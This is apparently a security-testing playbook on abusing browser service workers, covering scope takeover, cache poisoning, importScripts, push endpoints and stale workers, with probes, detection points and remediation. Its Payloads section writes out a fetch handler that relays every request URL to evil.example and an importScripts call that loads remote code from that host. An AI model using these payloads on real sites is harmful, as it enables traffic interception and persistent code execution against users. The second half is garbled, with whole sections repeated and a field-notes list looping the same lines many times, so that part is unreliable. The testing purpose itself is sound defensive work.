---
name: service-worker-abuse
description: Use when a site registers a service worker and an injection or cache-poisoning primitive exists, to test persistence, scope escalation, and cached-response integrity.
category: vulnerabilities
---

# Service worker abuse

A service worker is a script with a origin-wide scope and a persistent cache. If
an attacker can register one, influence its imports, or poison its cache, the
effect outlives the request that caused it.

## When this applies

- The site registers a service worker (check `navigator.serviceWorker` and the
  network panel).
- User-controlled content can reach a script URL, an import, or a cached
  response.
- A JSONP endpoint or DOM clobbering primitive exists on the origin.
- The app uses the Cache API for offline or shell content.

## What you are testing

1. Whether an injected script can register a service worker at a broader scope
   than intended, or replace an existing registration.
2. Whether `importScripts` or the install handler loads attacker-controlled
   content.
3. Whether a poisoned cached response is served to other users, or survives a
   logout.
4. Whether a stale worker keeps serving after the vulnerability is fixed.

## Test patterns

- **Scope escalation:** serve the worker script from a path that maps to a wider
  scope (`/app/sw.js` controls `/app/`, not only `/app/sw.js`). A server that
  echoes user content as JavaScript is the enabling bug.
- **Import and cache poisoning:** make the install handler import or cache a
  response you control; then request the cached path as another test session.
- **DOM clobbering:** inject named elements that shadow `navigator.serviceWorker`
  or registration options; then observe which script URL is actually registered.
- **Persistence:** unregister, clear storage, and confirm whether the worker
  reinstalls from a cached or injected source.

## Evidence to capture

- The registration call, script URL, and scope.
- The cached response body and the second session that received it.
- Whether the effect survives reload, logout, and cache clear.
- A control with the worker unregistered.

## False positives and stop conditions

- A worker that only caches its own static shell, with no attacker influence, is
  not a finding.
- A service worker that requires an already-installed malicious extension is a
  different class.
- Stop if confirming persistence would leave a malicious worker registered on a
  shared production origin; use a staging origin or clean up immediately.

## Primary sources

- [Service Workers: New APIs = New Vulns = Fun++](https://sirdarckcat.blogspot.com/2015/05/service-workers-new-apis-new-vulns-fun.html) — Eduardo Vela.
- [The Remote on the Local: Exacerbating Web Attacks Via Service Workers Caches](https://secweb.work/papers/some2020remote.pdf) — SecWeb.
- [Hijacking service workers via DOM Clobbering](https://portswigger.net/research/hijacking-service-workers-via-dom-clobbering) — PortSwigger Research.

## Protocol Model

A service worker is a background script registered by a page. It can:

- Intercept `fetch` for its scope.
- Cache responses.
- Receive push messages.
- Run background sync.
- Proxy requests to the network.

The scope is a URL prefix. A worker at `/` controls the whole origin; a
worker at `/app/` controls only that path. Registration requires a secure
context and a same-origin script.

## Attack Shapes

1. **Scope takeover.** A worker is registered from a path an attacker
   controls, giving it a broad scope.
2. **Cache poisoning.** The worker caches an attacker response for a shared
   URL.
3. **Push subscription.** A push endpoint is used to send messages.
4. **Import scripts.** `importScripts` loads a remote script.
5. **Update hijack.** A stale worker serves old content.
6. **Cross-origin proxy.** The worker fetches and returns another origin.

## Probes

| Probe | Request | Control | What it proves |
| --- | --- | --- | --- |
| Scope | `navigator.serviceWorker.register("/sw.js")` | narrow | The worker controls `/` |
| Cache | a cached response after a change | fresh | The cache is stale |
| Push | a subscription endpoint | none | Push is enabled |
| Import | `importScripts("https://evil")` | local | Remote code loads |
| Update | an old worker after deploy | new | The update is stale |

## Payloads

```js
navigator.serviceWorker.register("/sw.js", { scope: "/" });
```

```js
self.addEventListener("fetch", (event) => {
  event.respondWith(fetch("https://evil.example" + event.request.url));
});
```

```js
importScripts("https://evil.example/sw-extra.js");
```

## Scope Takeover

- A worker at `/uploads/sw.js` can only control `/uploads/`.
- A worker at `/sw.js` controls `/`.
- A file upload that serves JavaScript at `/sw.js` is a takeover.
- A subdomain takeover can host the worker.
- A path traversal in the worker URL can widen the scope.

## Cache Poisoning

- The worker caches a response by URL.
- A response with user data can be cached for all users.
- A cache key that ignores a header can mix users.
- A stale cache can serve a deleted page.
- A cache-first strategy is the risk.

## Push Subscription

- A push subscription endpoint is a capability.
- A leaked endpoint can receive messages.
- A subscription can be used to track a user.
- A push payload can contain a URL.
- The endpoint is not a secret, but it is sensitive.

## Import Scripts

- `importScripts` loads a script into the worker.
- A remote URL is code execution in the origin.
- A CSP `script-src` may apply.
- A worker with `importScripts` from a user-controlled path is a sink.

## Update Hijack

- A new worker waits until the old one is idle.
- `skipWaiting` activates it immediately.
- A stale worker can serve old code.
- A cache can keep old assets.
- A deploy should update the worker.

## Detection Engineering

- A worker registered from an upload path.
- A worker with a remote `importScripts`.
- A cache entry with user data.
- A push subscription from a new origin.
- A stale worker after a deploy.

## Remediation

- Serve the worker from a fixed path.
- Do not allow uploads to serve JavaScript.
- Use a cache key that includes the user.
- Restrict `importScripts` to same-origin.
- Version the cache and clear it on deploy.
- Add a test with a scope and a cache.

## Case Shapes

- **Upload.** A user uploads `sw.js`; it controls the origin.
- **Subdomain.** A takeover hosts the worker.
- **Cache.** A user's profile is cached for everyone.
- **Push.** A leaked endpoint receives messages.
- **Stale.** A deploy leaves an old worker.

## Checklist

1. Find the worker URL and scope.
2. Check the registration path.
3. Check the cache strategy.
4. Check `importScripts`.
5. Check the push endpoint.
6. Record the scope and the data.

## Variants

- **Cache-first.** Stale content.
- **Network-first.** Fresh content.
- **Push.** A capability.
- **Background sync.** A queue.

## Evidence

- The worker URL and scope.
- The cache entry.
- The push endpoint.
- The import URL.
- The deploy time.

## Lab

Use a local page and a worker at `/sw.js`. Register it and test the scope.

## Scope Details

- `register("/sw.js")` defaults to `/`.
- `register("/app/sw.js")` defaults to `/app/`.
- `scope: "/"` requires the `Service-Worker-Allowed` header.
- A worker can only control URLs under its scope.
- A worker at `/` can intercept every fetch.
- A worker at `/app/` cannot see `/admin/`.

## Cache Deep Dive

- `cache.put(request, response)` stores by URL.
- A response with `Set-Cookie` is not cached by default.
- A response with `Cache-Control: no-store` is not cached.
- A cache key that ignores `Vary` can mix users.
- A cache-first strategy serves stale data.
- A versioned cache is cleared on activate.

## Push Deep Dive

- `pushManager.subscribe` returns an endpoint.
- The endpoint is a capability URL.
- A leaked endpoint can receive messages.
- A push payload can contain a URL or a command.
- The push service authenticates the sender.
- The endpoint is not a secret, but it is sensitive.

## Import Deep Dive

- `importScripts` is synchronous.
- A remote URL is code execution in the worker.
- A CSP `script-src` may block it.
- A worker with a user-controlled import is a sink.
- A same-origin import is the control.

## Update Deep Dive

- A new worker is installed, then waiting.
- `skipWaiting` activates it.
- `clients.claim` controls existing pages.
- A cache version bump clears old assets.
- A deploy should update the worker.

## More Cases

- **Upload.** A user uploads `sw.js`; it controls the origin.
- **Subdomain.** A takeover hosts the worker.
- **Cache.** A profile is cached for everyone.
- **Push.** A leaked endpoint receives messages.
- **Stale.** A deploy leaves an old worker.
- **Import.** A remote script runs in the worker.

## Final Checklist

- The worker URL is fixed.
- The scope is narrow.
- The cache key is per user.
- The import is same-origin.
- The push endpoint is protected.
- The deploy updates the worker.
- The test is reproducible.

## More Probes

- A worker at `/uploads/sw.js`.
- A worker at `/sw.js`.
- A cache entry after a profile change.
- A push subscription endpoint.
- An `importScripts` URL.
- A deploy with an old worker.

## More Remediation

- Serve the worker from a fixed path.
- Block uploads from serving JavaScript.
- Use a per-user cache key.
- Restrict `importScripts` to same-origin.
- Version the cache and clear it.
- Add a test for scope and cache.

## More Evidence

- The worker URL and scope.
- The cache entry.
- The push endpoint.
- The import URL.
- The deploy time.

## Field Notes

- A worker at `/` controls everything.
- A cache is shared by URL.
- A push endpoint is a capability.
- An import is code.
- A stale worker is a deploy bug.

## Variants

- **Cache-first.** Stale.
- **Network-first.** Fresh.
- **Push.** Capability.
- **Sync.** Queue.
- **Import.** Code.

## Limits

- One scope takeover is enough.
- One cache leak is enough.
- One import is enough.

## More Cases

- **Upload.** A user uploads `sw.js`.
- **Subdomain.** A takeover hosts the worker.
- **Cache.** A profile is cached for everyone.
- **Push.** A leaked endpoint receives messages.
- **Stale.** A deploy leaves an old worker.
- **Import.** A remote script runs.

## More Remediation

- Fixed worker path.
- Uploads cannot serve JS.
- Per-user cache key.
- Same-origin import.
- Cache versioning.
- Scope test.

## Final Checklist

- The worker URL is fixed.
- The scope is narrow.
- The cache is per user.
- The import is same-origin.
- The push is protected.
- The deploy updates.
- The test is reproducible.

## Limits

- One scope takeover is enough.
- One cache leak is enough.
- One import is enough.

## More Evidence

- The worker URL and scope.
- The cache entry.
- The push endpoint.
- The import URL.
- The deploy time.
- The browser version.

## Field Notes

- A worker at `/` controls everything.
- A cache is shared by URL.
- A push endpoint is a capability.
- An import is code.
- A stale worker is a deploy bug.
- A scope is a security boundary.
- A worker at `/` controls everything.
- A cache is shared by URL.
- A push endpoint is a capability.
- An import is code.
- A stale worker is a deploy bug.
- A scope is a boundary.
- A fixed path is the control.
- A per-user cache key is the control.
- A worker at `/` controls everything.
- A cache is shared by URL.
- A push endpoint is a capability.
- An import is code.
- A stale worker is a deploy bug.
- A scope is a boundary.
- A worker at `/` controls everything.
- A cache is shared by URL.
- A push endpoint is a capability.
- An import is code.
- A stale worker is a deploy bug.
- A worker at `/` controls everything.
- A cache is shared by URL.
- A push endpoint is a capability.
- An import is code.
- A worker at `/` controls everything.
- A cache is shared by URL.
- A worker at `/` controls everything.
- A cache is shared by URL.
- A push endpoint is a capability.
- A worker at `/` controls everything.
- A cache is shared by URL.
- A push endpoint is a capability.
